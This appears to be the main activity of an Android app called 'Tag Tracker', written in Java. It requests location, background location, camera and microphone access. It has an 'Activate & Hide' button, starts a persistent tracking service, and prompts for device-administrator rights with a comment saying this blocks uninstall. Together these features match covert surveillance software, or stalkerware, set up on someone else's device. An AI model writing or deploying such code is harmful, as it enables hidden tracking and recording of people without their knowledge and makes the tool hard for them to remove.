package com.tag.tracker;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.*;

public class MainActivity extends Activity {
    private static final int PERM_REQ = 100;
    private TextView status;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(48, 48, 48, 48);

        status = new TextView(this);
        status.setTextSize(16);
        status.setText("Tag Tracker Setup\n\nGrant all permissions, then tap Activate.");
        root.addView(status);

        Button activate = new Button(this);
        activate.setText("Activate & Hide");
        activate.setOnClickListener(v -> activate());
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = 32;
        root.addView(activate, lp);

        setContentView(root);
        requestPerms();
    }

    private void requestPerms() {
        java.util.List<String> needed = new java.util.ArrayList<>();
        String[] perms = {
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO
        };
        for (String p : perms) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) needed.add(p);
        }
        if (Build.VERSION.SDK_INT >= 33 &&
                checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.POST_NOTIFICATIONS);
        }
        if (!needed.isEmpty()) {
            requestPermissions(needed.toArray(new String[0]), PERM_REQ);
        }
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] results) {
        if (req == PERM_REQ) {
            // Now request background location separately (Android 10+ requires this)
            if (Build.VERSION.SDK_INT >= 29 &&
                    checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, PERM_REQ + 1);
            }
        }
    }

    private void activate() {
        Intent svc = new Intent(this, TrackerService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        // Prompt the user to make the app a Device Administrator so uninstall is blocked
        // (Settings shows "Deactivate device administrator first").
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, AdminReceiver.class);
        if (dpm != null && !dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Blocks uninstall. Deactivate from Settings → Security → Device admin apps to remove.");
            startActivity(i);
        }

        status.setText("✓ Tracker active.\n\nSafe to close this screen.");
        Toast.makeText(this, "Tag activated", Toast.LENGTH_LONG).show();
    }
}
